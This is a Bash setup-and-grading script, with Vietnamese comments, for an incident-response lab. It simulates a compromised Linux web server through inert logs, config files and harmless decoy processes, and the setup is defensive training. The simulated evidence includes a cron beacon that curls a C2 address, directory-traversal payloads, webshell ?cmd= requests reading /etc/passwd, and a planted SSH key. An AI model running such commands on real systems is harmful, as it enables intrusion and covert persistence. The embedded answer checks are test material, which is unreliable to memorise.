#!/usr/bin/env bash
# Lab c7-b6 — Dự án: ứng phó sự cố trên máy Linux
# Cách dùng: bash lab.sh setup | check | reset
#
# An toàn: mọi "bằng chứng" trong may-nghi-van/ chỉ là file văn bản trơ.
# Lab KHÔNG cài gì vào crontab, ~/.ssh hay /etc thật, không chạy file nào trong đó.
# Hai tiến trình "đáng ngờ" là sleep (đổi tên) và một listener python vô hại
# chỉ nghe trên 127.0.0.1; reset sẽ dừng cả hai.

LAB_ID="c7-b6"
LAB_TITLE="Dự án: ứng phó sự cố trên máy Linux"
source "$(dirname "${BASH_SOURCE[0]}")/../lib/lab-common.sh"

PYTHON="${LAB_PYTHON:-python3}"
PORT=18766
SRV="$LAB_DIR/.srv"
STATE="$SRV/.state"
HOST_DIR="$LAB_DIR/may-nghi-van"
EVID="$LAB_DIR/evidence"
WORK="$LAB_DIR/work"
CACHE="$LAB_DIR/.cache"
REPORT="$LAB_DIR/bao-cao-su-co.md"

HOSTN="srv-web02"
ATTACKER="198.51.100.77"
C2_IP="203.0.113.50"
NEW_USER="backupadmin"
FAKE_NAME="[kworker/u8:3]"
OLD_TIME="2026-06-15 09:00:00"

UA_WIN="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"
UA_MAC="Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15"
UA_SCAN="gobuster/3.6"
UA_CURL="curl/8.5.0"
UA_ATK="Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"

# --- Tiện ích cục bộ ----------------------------------------------------
_port_open() { (exec 3<>"/dev/tcp/127.0.0.1/$1") 2>/dev/null; }
_st() { cat "$STATE/$1" 2>/dev/null; }
_sha() { sha256sum "$1" 2>/dev/null | awk '{ print $1 }'; }

# _ts GIÂY_TỪ_NỬA_ĐÊM → "Dec 11 HH:MM:SS"
_ts() { printf 'Dec 11 %02d:%02d:%02d' $(($1 / 3600)) $(($1 % 3600 / 60)) $(($1 % 60)); }

# _log GIÂY TIẾN_TRÌNH THÔNG_ĐIỆP → một dòng auth.log kiểu syslog
_log() { printf '%s %s %s: %s\n' "$(_ts "$1")" "$HOSTN" "$2" "$3"; }

# _sudo GIÂY LỆNH → một dòng sudo của user deploy
_sudo() {
  _log "$1" "sudo" "  deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=$2"
}

# _alog GIÂY IP "METHOD ĐƯỜNG_DẪN" MÃ KÍCH_THƯỚC UA → một dòng access.log (combined)
_alog() {
  printf '%s - - [11/Dec/2026:%02d:%02d:%02d +0700] "%s HTTP/1.1" %s %s "-" "%s"\n' \
    "$2" $(($1 / 3600)) $(($1 % 3600 / 60)) $(($1 % 60)) "$3" "$4" "$5" "$6"
}

# --- Máy nghi vấn: log -------------------------------------------------
_gen_auth_log() {
  local t i u p
  local -a users=(root admin deploy ubuntu test oracle)
  {
    _log 301  "CRON[2101]" "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)"
    _log 301  "CRON[2101]" "pam_unix(cron:session): session closed for user root"
    _log 1214 "sshd[2110]" "Accepted publickey for lan from 10.0.5.21 port 50122 ssh2: ED25519 SHA256:mockLanKeyC7B6"
    _log 1214 "sshd[2110]" "pam_unix(sshd:session): session opened for user lan(uid=1000) by (uid=0)"
    _log 1231 "sudo" "     lan : TTY=pts/0 ; PWD=/home/lan ; USER=root ; COMMAND=/usr/bin/systemctl status apache2"
    _log 2102 "sshd[2110]" "pam_unix(sshd:session): session closed for user lan"

    # Bot dò mật khẩu root (nhiễu nền)
    for ((i = 0; i < 5; i++)); do
      _log $((2830 + i * 4)) "sshd[$((2150 + i))]" "Failed password for root from 192.0.2.140 port $((41000 + i * 5)) ssh2"
    done
    _log 3601 "CRON[2201]" "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)"

    # Đợt 1: brute-force nhiều user
    t=5525
    for ((i = 0; i < 36; i++)); do
      u="${users[i % 6]}"
      p=$((51000 + i * 11))
      if [[ "$u" == root || "$u" == deploy ]]; then
        _log "$t" "sshd[$((2300 + i))]" "Failed password for $u from $ATTACKER port $p ssh2"
      else
        _log "$t" "sshd[$((2300 + i))]" "Invalid user $u from $ATTACKER port $p"
        _log "$t" "sshd[$((2300 + i))]" "Failed password for invalid user $u from $ATTACKER port $p ssh2"
      fi
      t=$((t + 6))
    done
    # Đợt 2: chỉ nhắm vào deploy
    t=5880
    for ((i = 0; i < 12; i++)); do
      _log "$t" "sshd[$((2340 + i))]" "Failed password for deploy from $ATTACKER port $((52100 + i * 7)) ssh2"
      t=$((t + 15))
    done
    _log 6112 "sshd[2398]" "Accepted password for deploy from $ATTACKER port 52944 ssh2"
    _log 6112 "sshd[2398]" "pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)"

    # Sau khi vào được: tạo tài khoản, cài khoá SSH, cron, xoá dấu vết
    _sudo 6190 "/usr/sbin/useradd -m -s /bin/bash $NEW_USER"
    _log  6190 "sudo" "pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=1001)"
    _log  6190 "useradd[2410]" "new group: name=$NEW_USER, GID=1002"
    _log  6190 "useradd[2410]" "new user: name=$NEW_USER, UID=1002, GID=1002, home=/home/$NEW_USER, shell=/bin/bash, from=/dev/pts/1"
    _sudo 6221 "/usr/sbin/usermod -aG sudo $NEW_USER"
    _log  6221 "usermod[2415]" "add '$NEW_USER' to group 'sudo'"
    _sudo 6245 "/usr/bin/mkdir -p /home/$NEW_USER/.ssh"
    _sudo 6259 "/usr/bin/tee -a /home/$NEW_USER/.ssh/authorized_keys"
    _sudo 6262 "/usr/bin/chown -R $NEW_USER:$NEW_USER /home/$NEW_USER/.ssh"
    _sudo 6302 "/usr/bin/crontab -u $NEW_USER /tmp/.c"
    _sudo 6450 "/usr/bin/truncate -s 0 /var/log/apache2/error.log"
    _sudo 6470 "/usr/bin/rm -f /tmp/.c"
    _log 6492 "sshd[2398]" "Received disconnect from $ATTACKER port 52944:11: disconnected by user"
    _log 6492 "sshd[2398]" "pam_unix(sshd:session): session closed for user deploy"
    _log 7201 "CRON[2501]" "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)"

    # Quay lại bằng khoá SSH đã cài (persistence)
    _log 9005 "sshd[2602]" "Accepted publickey for $NEW_USER from $ATTACKER port 53110 ssh2: ED25519 SHA256:FAKEattackerKeyLabC7B6"
    _log 9005 "sshd[2602]" "pam_unix(sshd:session): session opened for user $NEW_USER(uid=1002) by (uid=0)"
    _log 9700 "sshd[2602]" "pam_unix(sshd:session): session closed for user $NEW_USER"
    _log 10801 "CRON[2701]" "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)"

    # Sáng hôm sau: admin lan vào làm việc bình thường
    _log 29100 "sshd[3101]" "Accepted publickey for lan from 10.0.5.21 port 51840 ssh2: ED25519 SHA256:mockLanKeyC7B6"
    _log 29100 "sshd[3101]" "pam_unix(sshd:session): session opened for user lan(uid=1000) by (uid=0)"
    _log 29130 "sudo" "     lan : TTY=pts/0 ; PWD=/home/lan ; USER=root ; COMMAND=/usr/bin/tail -n 50 /var/log/apache2/error.log"
  } > "$HOST_DIR/var/log/auth.log"
}

_gen_access_log() {
  local i t ip
  local -a pages=(
    "GET /|200|5120" "GET /css/style.css|200|1830" "GET /js/app.js|200|2210"
    "GET /img/logo.png|200|8840" "GET /login.php|200|1490" "POST /login.php|302|0"
    "GET /dashboard.php|200|6630" "GET /download.php?file=bao-gia-2026.pdf|200|48211"
    "GET /favicon.ico|404|196" "GET /download.php?file=huong-dan.pdf|200|120544"
  )
  local -a enum=(
    "/admin|404" "/administrator|404" "/backup|404" "/backup.zip|404" "/.git/HEAD|404"
    "/.env|404" "/phpmyadmin|404" "/wp-login.php|404" "/config.php.bak|404"
    "/server-status|403" "/test.php|404" "/old|404" "/db.sql|404" "/api|404"
    "/robots.txt|404" "/uploads|301" "/upload.php|200" "/download.php|200"
  )
  local -a trav=(
    "/download.php?file=../../../../etc/passwd|403|199"
    "/download.php?file=....//....//....//etc/passwd|403|199"
    "/download.php?file=..%2f..%2f..%2f..%2fetc%2fpasswd|403|199"
    "/download.php?file=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd|500|612"
    "/download.php?file=%2E%2E%2F%2E%2E%2F%2E%2E%2Fetc%2Fshadow|500|612"
    "/download.php?file=..%252f..%252f..%252fetc%252fpasswd|200|1874"
    "/download.php?file=..%252f..%252f..%252fhome%252fdeploy%252f.ssh%252fid_rsa|404|196"
  )
  local -a shell=(
    "cmd=id|54" "cmd=uname%20-a|112" "cmd=cat%20/etc/passwd|1874"
    "cmd=ls%20-la%20/home|310" "cmd=cat%20/home/deploy/ghi-chu.txt|96"
  )
  local -a f
  {
    # Truy cập bình thường đầu đêm
    t=130
    for ((i = 0; i < 20; i++)); do
      IFS='|' read -r -a f <<<"${pages[i % 10]}"
      if ((i % 3 == 0)); then ip="10.0.5.34"; elif ((i % 3 == 1)); then ip="192.0.2.10"; else ip="192.0.2.88"; fi
      if ((i % 2 == 0)); then
        _alog "$t" "$ip" "${f[0]}" "${f[1]}" "${f[2]}" "$UA_WIN"
      else
        _alog "$t" "$ip" "${f[0]}" "${f[1]}" "${f[2]}" "$UA_MAC"
      fi
      t=$((t + 170))
    done

    # Dò thư mục bằng công cụ tự động
    t=3730
    for ((i = 0; i < ${#enum[@]}; i++)); do
      IFS='|' read -r -a f <<<"${enum[i]}"
      _alog "$t" "$ATTACKER" "GET ${f[0]}" "${f[1]}" 196 "$UA_SCAN"
      t=$((t + 2))
    done

    # Thử directory traversal với nhiều kiểu mã hoá
    t=4080
    for ((i = 0; i < ${#trav[@]}; i++)); do
      IFS='|' read -r -a f <<<"${trav[i]}"
      _alog "$t" "$ATTACKER" "GET ${f[0]}" "${f[1]}" "${f[2]}" "$UA_CURL"
      t=$((t + 25))
    done

    # Tải webshell lên qua form upload rồi dùng nó chạy lệnh
    _alog 4540 "$ATTACKER" "POST /upload.php" 200 87 "$UA_ATK"
    t=4565
    for ((i = 0; i < ${#shell[@]}; i++)); do
      IFS='|' read -r -a f <<<"${shell[i]}"
      _alog "$t" "$ATTACKER" "GET /uploads/img-cache.php?${f[0]}" 200 "${f[1]}" "$UA_ATK"
      t=$((t + 40))
    done

    # Sau nửa đêm và buổi sáng: truy cập bình thường
    t=7500
    for ((i = 0; i < 6; i++)); do
      IFS='|' read -r -a f <<<"${pages[(i + 3) % 10]}"
      _alog "$t" "192.0.2.10" "${f[0]}" "${f[1]}" "${f[2]}" "$UA_MAC"
      t=$((t + 300))
    done
    t=29400
    for ((i = 0; i < 8; i++)); do
      IFS='|' read -r -a f <<<"${pages[i % 10]}"
      _alog "$t" "10.0.5.34" "${f[0]}" "${f[1]}" "${f[2]}" "$UA_WIN"
      t=$((t + 45))
    done
  } > "$HOST_DIR/var/log/apache2/access.log"
}

# --- Máy nghi vấn: file hệ thống (văn bản trơ) --------------------------
_gen_host_files() {
  local h="$HOST_DIR"
  mkdir -p "$h/etc/ssh" "$h/var/log/apache2" "$h/var/spool/cron/crontabs" \
    "$h/var/www/html/uploads" "$h/home/lan/.ssh" "$h/home/deploy" "$h/home/$NEW_USER/.ssh"

  cat > "$h/README-MAY-NGHI-VAN.txt" <<'EOF'
Đây là BẢN SAO VĂN BẢN của máy srv-web02 (giả lập cho lab c7-b6).
Mọi file ở đây chỉ để đọc và phân tích. Không file nào chạy được.
KHÔNG chép các file này vào /etc, ~/.ssh hay crontab của máy bạn.
EOF
  printf '%s\n' "$HOSTN" > "$h/etc/hostname"
  cat > "$h/etc/os-release" <<'EOF'
PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"
NAME="Debian GNU/Linux"
VERSION_ID="12"
ID=debian
EOF
  cat > "$h/etc/passwd" <<EOF
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
messagebus:x:100:107::/nonexistent:/usr/sbin/nologin
sshd:x:101:65534::/run/sshd:/usr/sbin/nologin
lan:x:1000:1000:Lan Nguyen,,,:/home/lan:/bin/bash
deploy:x:1001:1001:Deploy user,,,:/home/deploy:/bin/bash
$NEW_USER:x:1002:1002::/home/$NEW_USER:/bin/bash
EOF
  cat > "$h/etc/group" <<EOF
root:x:0:
sudo:x:27:lan,$NEW_USER
www-data:x:33:
lan:x:1000:
deploy:x:1001:
$NEW_USER:x:1002:
EOF
  cat > "$h/etc/ssh/sshd_config" <<'EOF'
# Trích sshd_config của srv-web02
Port 22
PermitRootLogin yes
PasswordAuthentication yes
PubkeyAuthentication yes
MaxAuthTries 6
EOF
  printf '%s\n' "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockKhoaCuaLanChiDungTrongLabC7B6xxxxxxxxxx lan@soc-laptop" \
    > "$h/home/lan/.ssh/authorized_keys"
  printf '%s\n' "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKhongPhaiKhoaThatChiDungChoLabC7B6xxxxxxxx attacker@lab" \
    > "$h/home/$NEW_USER/.ssh/authorized_keys"
  printf '%s\n' "Ghi chú deploy: nhớ đổi mật khẩu mặc định sau khi bàn giao." > "$h/home/deploy/ghi-chu.txt"
  cat > "$h/var/spool/cron/crontabs/$NEW_USER" <<EOF
# [LAB c7-b6] Bản sao văn bản để phân tích. KHÔNG cài vào crontab thật.
# DO NOT EDIT THIS FILE - edit the master and reinstall.
# (/tmp/.c installed on Thu Dec 11 01:45:02 2026)
*/5 * * * * /usr/bin/curl -fsS -m 5 "http://$C2_IP:8080/b?h=$HOSTN" -o /dev/null
EOF
  printf '%s\n' "<!-- [LAB c7-b6] index.php giả lập: chỉ là văn bản -->" > "$h/var/www/html/index.php"
  printf '%s\n' "<!-- [LAB c7-b6] upload.php giả lập: không kiểm tra đuôi file tải lên -->" > "$h/var/www/html/upload.php"
  printf '%s\n' "<!-- [LAB c7-b6] download.php giả lập: tham số file= không được chuẩn hoá -->" > "$h/var/www/html/download.php"
  printf '%s\n' "[LAB c7-b6] ảnh đại diện giả lập" > "$h/var/www/html/uploads/avatar-01.png"
  cat > "$h/var/www/html/uploads/img-cache.php" <<'EOF'
<?php
// [LAB c7-b6] Webshell GIẢ LẬP: file này chỉ có chú thích, không có mã chạy được.
// Webshell thật thường lấy tham số ?cmd= rồi đưa vào system() hay exec(),
// vì vậy web server (www-data) sẽ sinh ra tiến trình sh/bash.
EOF
  _gen_auth_log
  _gen_access_log
  : > "$h/var/log/apache2/error.log"

  # Đặt thời gian sửa đổi giống máy thật: file cũ từ tháng 6, file bị động chạm đêm 11/12.
  find "$h" -type f -exec touch -d "$OLD_TIME" {} +
  touch -d "2026-12-11 01:15:40" "$h/var/www/html/uploads/img-cache.php"
  touch -d "2026-12-11 01:43:10" "$h/etc/passwd" "$h/etc/group"
  touch -d "2026-12-11 01:44:19" "$h/home/$NEW_USER/.ssh/authorized_keys"
  touch -d "2026-12-11 01:45:02" "$h/var/spool/cron/crontabs/$NEW_USER"
  touch -d "2026-12-11 01:47:30" "$h/var/log/apache2/error.log"
  touch -d "2026-12-11 08:05:30" "$h/var/log/auth.log"
  touch -d "2026-12-11 08:15:15" "$h/var/log/apache2/access.log"
}

# --- Chứng cứ tĩnh: ảnh đĩa và phiếu chain of custody -------------------
_gen_disk() {
  local img="$EVID/disk.img"
  dd if=/dev/zero of="$img" bs=1048576 count=4 status=none
  printf '%s\n' "*/5 * * * * /usr/bin/curl -fsS -m 5 \"http://$C2_IP:8080/b?h=$HOSTN\" -o /dev/null" |
    dd of="$img" bs=1024 seek=1024 conv=notrunc status=none
  printf '%s\n' 'Content-Disposition: form-data; name="file"; filename="img-cache.php"' |
    dd of="$img" bs=1024 seek=2048 conv=notrunc status=none
  printf '%s\n' "FLAG{phan_tich_tren_ban_sao_khong_dung_ban_goc}" |
    dd of="$img" bs=1024 seek=3072 conv=notrunc status=none
  chmod 444 "$img"
  _sha "$img" > "$STATE/disk_sha256"

  cat > "$EVID/chain-of-custody.txt" <<'EOF'
PHIẾU CHUỖI LƯU KÝ CHỨNG CỨ (CHAIN OF CUSTODY)
Giữ nguyên các nhãn bên trái dấu ":", chỉ điền phần bên phải.
=================================================================
Mã vụ việc            : IR-2026-1211-01
Mã chứng cứ           : EV-01
Mô tả                 : Ảnh đĩa disk.img của máy srv-web02
Người thu thập         : <tên bạn>
Thời gian thu thập     : <kết quả của: date -u '+%F %T UTC'>
Địa điểm lưu           : ~/lab/c7-b6/evidence (chỉ đọc)
Công cụ               : <ví dụ: dd, sha256sum (ghi cả phiên bản)>
SHA-256 bản gốc       : <hash của evidence/disk.img>
SHA-256 bản làm việc  : <hash của work/disk-copy.img>
Người nhận            : <tên người nhận>
Mục đích chuyển giao   : <ví dụ: phân tích trên bản làm việc>
Chữ ký                : <ký tên>

NHẬT KÝ BÀN GIAO
Thời gian | Người giao | Người nhận | Mục đích | Ghi chú
--------- | ---------- | ---------- | -------- | -------
EOF
}

_gen_report_template() {
  cat > "$LAB_DIR/mau-bao-cao-su-co.md" <<'EOF'
# Báo cáo sự cố: <tiêu đề ngắn>

- Mã vụ việc: IR-2026-1211-01
- Người điều tra: <tên bạn>
- Ngày lập: <ngày>
- Máy bị ảnh hưởng: srv-web02 (bản sao trong may-nghi-van/)
- Giai đoạn IR hiện tại: <ví dụ: đã ngăn chặn, chuẩn bị loại bỏ>

## Tóm tắt

<3-4 câu: chuyện gì đã xảy ra, kẻ tấn công vào bằng đường nào, mức độ nghiêm trọng>

## Dòng thời gian

| Thời điểm (giờ máy, +07:00) | Nguồn log | Sự kiện |
|---|---|---|
| ... | ... | ... |

## IoC

- IP tấn công:
- Tài khoản bị chiếm:
- Tài khoản lạ được tạo:
- Webshell:
- Địa chỉ C2 (beacon):
- Tiến trình chạy từ file đã xoá (tên giả, PID):
- Cổng lắng nghe lạ:
- Dấu hiệu xoá dấu vết:

## Sự thật và suy luận

| Sự thật (có bằng chứng) | Bằng chứng |
|---|---|
| ... | file + dòng log |

| Suy luận (khả năng) | Dựa trên |
|---|---|
| ... | ... |

## Ngăn chặn đã làm

1. ...

## Khuyến nghị

1. Loại bỏ (eradication): ...
2. Phục hồi (recovery): ...
3. Bài học (lessons learned): ...
EOF
}

# --- Tiến trình sống (vô hại) ------------------------------------------
_write_listener() {
  cat > "$CACHE/.svc-update.py" <<'PYEOF'
#!/usr/bin/env python3
"""Listener 'la' cho lab c7-b6. Vo hai, chi lang nghe tren 127.0.0.1."""
import socket
import sys

PORT = int(sys.argv[1])


def main():
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", PORT))
    srv.listen(5)
    while True:
        conn, _addr = srv.accept()
        try:
            conn.sendall(b"svc-update 1.0 ready\n")
        except OSError:
            pass
        finally:
            conn.close()


if __name__ == "__main__":
    main()
PYEOF
}

_start_artifacts() {
  local pid exe tries
  mkdir -p "$CACHE"

  # 1) Bản sao của sleep chạy từ thư mục ẩn, đội tên luồng kernel, rồi file bị xoá.
  cp "$(command -v sleep)" "$CACHE/kworkerd" || { err "Không sao chép được sleep."; exit 1; }
  chmod 755 "$CACHE/kworkerd"
  _sha "$CACHE/kworkerd" > "$STATE/bin_sha256"
  start_bg bash -c 'exec -a "$1" "$0" 86400' "$CACHE/kworkerd" "$FAKE_NAME"
  pid="$(tail -n 1 "$PID_FILE")"
  printf '%s\n' "$pid" > "$STATE/deleted_pid"
  tries=50
  while ((tries-- > 0)); do
    exe="$(readlink "/proc/$pid/exe" 2>/dev/null)"
    [[ "$exe" == *kworkerd* ]] && break
    sleep 0.1
  done
  rm -f "$CACHE/kworkerd" 2>/dev/null
  if readlink "/proc/$pid/exe" 2>/dev/null | grep -q '(deleted)'; then
    info "Đã tạo tiến trình chạy từ file đã bị xoá (mô phỏng mã độc tự xoá)."
  else
    warn "Không xác nhận được '(deleted)' qua /proc/$pid/exe. Lab này cần chạy trên Linux (Kali)."
  fi

  # 2) Listener lạ trên 127.0.0.1
  _write_listener
  start_bg "$PYTHON" "$CACHE/.svc-update.py" "$PORT"
  tail -n 1 "$PID_FILE" > "$STATE/listener_pid"
  if ! wait_port "$PORT" 5; then
    err "Listener giả lập không khởi động được. Kiểm tra: $PYTHON --version"
    exit 1
  fi
}

do_setup() {
  need_cmd "$PYTHON" sha256sum dd find || exit 1
  need_cmd ss lsof || warn "Thiếu ss/lsof: sudo apt install -y iproute2 lsof"
  if _port_open "$PORT"; then
    err "Cổng $PORT đang bị chiếm. Xem ai giữ cổng: ss -tlnp | grep $PORT"
    err "Giải phóng cổng rồi chạy: bash lab.sh reset && bash lab.sh setup"
    exit 1
  fi
  mkdir -p "$STATE" "$HOST_DIR" "$EVID" "$WORK"

  _gen_host_files
  _gen_disk
  _gen_report_template
  _start_artifacts

  cat > "$LAB_DIR/README-LAB.txt" <<EOF
Lab c7-b6: ứng phó sự cố trên máy Linux.
- may-nghi-van/ : bản sao VĂN BẢN của máy srv-web02 (log, /etc, home, cron, web). Chỉ đọc.
- evidence/     : nơi lưu chứng cứ: disk.img (chỉ đọc), phiếu chain-of-custody.txt, dữ liệu bạn thu.
- work/         : nơi làm việc trên BẢN SAO, không đụng bản gốc.
- answers/      : câu trả lời dạng chữ.
- mau-bao-cao-su-co.md : mẫu báo cáo. Bản hoàn chỉnh lưu ở bao-cao-su-co.md
Trên máy BẠN đang có 2 tiến trình đáng ngờ (vô hại, do lab tạo). Thu chứng cứ trước khi dừng chúng.
EOF
  info "Máy nghi vấn đã sẵn sàng tại: $HOST_DIR"
  info "Có 2 tiến trình đáng ngờ đang chạy trên máy bạn. Đừng dừng chúng trước khi thu chứng cứ."
}

# --- Đáp án tính độc lập từ dữ liệu ------------------------------------
_AUTH() { printf '%s' "$HOST_DIR/var/log/auth.log"; }
_ACC() { printf '%s' "$HOST_DIR/var/log/apache2/access.log"; }

_top_failed_ip() {
  awk '/Failed password/ { for (i = 1; i < NF; i++) if ($i == "from") print $(i + 1) }' "$(_AUTH)" |
    sort | uniq -c | sort -k1,1nr | head -n 1 | awk '{ print $2 }'
}

_compromised_user() {
  awk -v ip="$(_top_failed_ip)" '/Accepted password/ && index($0, " from " ip " ") {
    for (i = 1; i < NF; i++) if ($i == "from") { print $(i - 1); exit } }' "$(_AUTH)"
}

_new_account() {
  awk -F'name=' '/new user:/ { split($2, a, ","); print a[1]; exit }' "$(_AUTH)"
}

_persist_time() {
  awk -v u="$(_new_account)" -v ip="$(_top_failed_ip)" \
    'index($0, "Accepted publickey for " u " from " ip " ") { print $3; exit }' "$(_AUTH)"
}

_traversal_count() { grep -ciE '\.\.|%2e%2e' "$(_ACC)"; }

_webshell_path() {
  awk '$7 ~ /cmd=/ { p = $7; q = index(p, "?"); if (q) p = substr(p, 1, q - 1); print p }' "$(_ACC)" |
    sort | uniq -c | sort -k1,1nr | head -n 1 | awk '{ print $2 }'
}

# _re_escape CHUỖI — thoát dấu chấm để dùng trong regex
_re_escape() { printf '%s' "$1" | sed 's/[.]/\\./g'; }

# --- Hàm chấm ----------------------------------------------------------
_volatile_ok() {
  local net="$EVID/01-ket-noi-mang.txt" pss="$EVID/02-tien-trinh.txt" lg="$EVID/03-dang-nhap.txt"
  [[ -s "$net" && -s "$pss" && -s "$lg" ]] || return 1
  grep -qF ":$PORT" "$net" || return 1
  grep -qw -- "$(_st deleted_pid)" "$pss" && grep -qw -- "$(_st listener_pid)" "$pss" || return 1
  grep -qE 'begins|reboot' "$lg" || grep -qF -- "$(id -un)" "$lg" || return 1
  # Thứ tự: mạng → tiến trình → đăng nhập (file sau không được cũ hơn file trước)
  [[ ! "$pss" -ot "$net" && ! "$lg" -ot "$pss" ]]
}

_contained_ok() {
  local d l
  d="$(_st deleted_pid)"
  l="$(_st listener_pid)"
  [[ -n "$d" && -n "$l" ]] || return 1
  if kill -0 "$d" 2>/dev/null || kill -0 "$l" 2>/dev/null || _port_open "$PORT"; then
    return 1
  fi
  [[ -f "$EVID/kworkerd.bin" && "$(_sha "$EVID/kworkerd.bin")" == "$(_st bin_sha256)" ]]
}

# _form_line_has "nhãn" HASH — dòng có nhãn trong phiếu chứa đúng hash
_form_line_has() {
  grep -- "$1" "$EVID/chain-of-custody.txt" 2>/dev/null | tr '[:upper:]' '[:lower:]' | grep -qF -- "$2"
}

_custody_ok() {
  local h="$(_st disk_sha256)" orig="$EVID/disk.img" copy="$WORK/disk-copy.img"
  [[ -n "$h" && -f "$orig" && -f "$copy" ]] || return 1
  [[ "$(_sha "$orig")" == "$h" && "$(_sha "$copy")" == "$h" ]] || return 1
  _form_line_has "SHA-256 bản gốc" "$h" && _form_line_has "SHA-256 bản làm việc" "$h"
}

_auth_entry_ok() {
  ans_eq ip-tan-cong.txt "$(_top_failed_ip)" && ans_eq tk-bi-chiem.txt "$(_compromised_user)"
}

_auth_persist_ok() {
  local t
  t="$(_persist_time)"
  [[ -n "$t" ]] || return 1
  ans_eq tk-moi.txt "$(_new_account)" && ans_has gio-persistence.txt "(^|[^0-9])${t}([^0-9]|$)"
}

_web_ok() {
  local p got
  p="$(_webshell_path)"
  [[ -n "$p" ]] || return 1
  ans_num so-traversal.txt "$(_traversal_count)" || return 1
  got="$(ans webshell.txt | head -n 1)"
  [[ -n "$got" ]] && grep -qiE "(^|/)$(_re_escape "${p#/}")([?].*)?$" <<<"$got"
}

_persist_ok() {
  local got shell
  got="$(ans persistence.txt)" || return 1
  shell="$(basename "$(_webshell_path)")"
  grep -q 'authorized_keys' <<<"$got" &&
    grep -qE "cron.*$(_new_account)" <<<"$got" &&
    grep -qF -- "$shell" <<<"$got"
}

_report_ok() {
  local f="$REPORT" h v
  [[ -f "$f" ]] || return 1
  for h in "Tóm tắt" "Dòng thời gian" "IoC" "Sự thật và suy luận" "Ngăn chặn đã làm" "Khuyến nghị"; do
    grep -qiE "^#+[[:space:]]*$h" "$f" || return 1
  done
  for v in "$(_top_failed_ip)" "$(_compromised_user)" "$(_new_account)" "$C2_IP" \
    "$(basename "$(_webshell_path)")"; do
    [[ -n "$v" ]] && grep -qF -- "$v" "$f" || return 1
  done
}

do_check() {
  if [[ ! -d /proc/self ]]; then
    warn "Máy này không có /proc: các nhiệm vụ 1–4 chỉ làm được trên Linux (Kali)."
  fi

  check "NV1: Thu dữ liệu dễ bay hơi theo thứ tự (mạng → tiến trình → đăng nhập)" \
    "ss -tunap > evidence/01-ket-noi-mang.txt; rồi ps auxww > evidence/02-tien-trinh.txt; rồi who và last > evidence/03-dang-nhap.txt. Làm TRƯỚC khi dừng tiến trình" \
    _volatile_ok

  check "NV2: PID của tiến trình chạy từ file đã bị xoá" \
    "ls -l /proc/*/exe 2>/dev/null | grep deleted, hoặc lsof +L1" \
    ans_num pid-file-xoa.txt "$(_st deleted_pid)"

  check "NV3: PID đang giữ cổng lạ $PORT" \
    "ss -tlnp | grep $PORT → phần pid=... trong cột Process" \
    ans_num pid-cong-la.txt "$(_st listener_pid)"

  check "NV4: Ngăn chặn: đã giữ bản sao file thực thi rồi dừng cả 2 tiến trình" \
    "Trước khi kill: cp /proc/<PID>/exe evidence/kworkerd.bin. Sau đó kill <PID> cho cả hai, kiểm tra lại bằng ss và ps" \
    _contained_ok

  check "NV5: Bản làm việc work/disk-copy.img khớp hash bản gốc, phiếu ghi đủ 2 hash" \
    "sha256sum evidence/disk.img; dd if=evidence/disk.img of=work/disk-copy.img bs=1M; sha256sum work/disk-copy.img; dán hash vào 2 dòng SHA-256 của phiếu" \
    _custody_ok

  check "NV6a: IP tấn công và tài khoản bị chiếm (auth.log)" \
    "Đếm IP sau chữ 'from' trên dòng Failed password; rồi tìm dòng 'Accepted password' của IP đó" \
    _auth_entry_ok

  check "NV6b: Tài khoản mới tạo và giờ đăng nhập persistence bằng khoá SSH" \
    "grep 'new user' auth.log; rồi grep 'Accepted publickey for <tài khoản mới>' auth.log, ghi dạng HH:MM:SS" \
    _auth_persist_ok

  check "NV7: Số request directory traversal và đường dẫn webshell (access.log)" \
    "grep -ciE '\\.\\.|%2e%2e' access.log; webshell là file nhận tham số cmd= (cột thứ 7, bỏ phần sau dấu ?)" \
    _web_ok

  check "NV8: Liệt kê đủ các vị trí persistence (khoá SSH, cron, webshell)" \
    "find may-nghi-van -type f -newermt '2026-12-11 00:00' -ls; ghi mỗi vị trí một dòng" \
    _persist_ok

  check "NV9: bao-cao-su-co.md đủ 6 mục và nêu các IoC chính" \
    "cp mau-bao-cao-su-co.md bao-cao-su-co.md rồi điền; giữ nguyên tiêu đề ##; nêu IP, 2 tài khoản, IP C2, tên webshell" \
    _report_ok
}

do_reset_extra() {
  local pid
  for pid in "$(_st deleted_pid)" "$(_st listener_pid)"; do
    [[ -n "$pid" ]] && kill "$pid" 2>/dev/null
  done
  if command -v pkill >/dev/null 2>&1; then
    pkill -f "$CACHE/.svc-update.py" 2>/dev/null
  fi
  return 0
}

lab_main "$@"
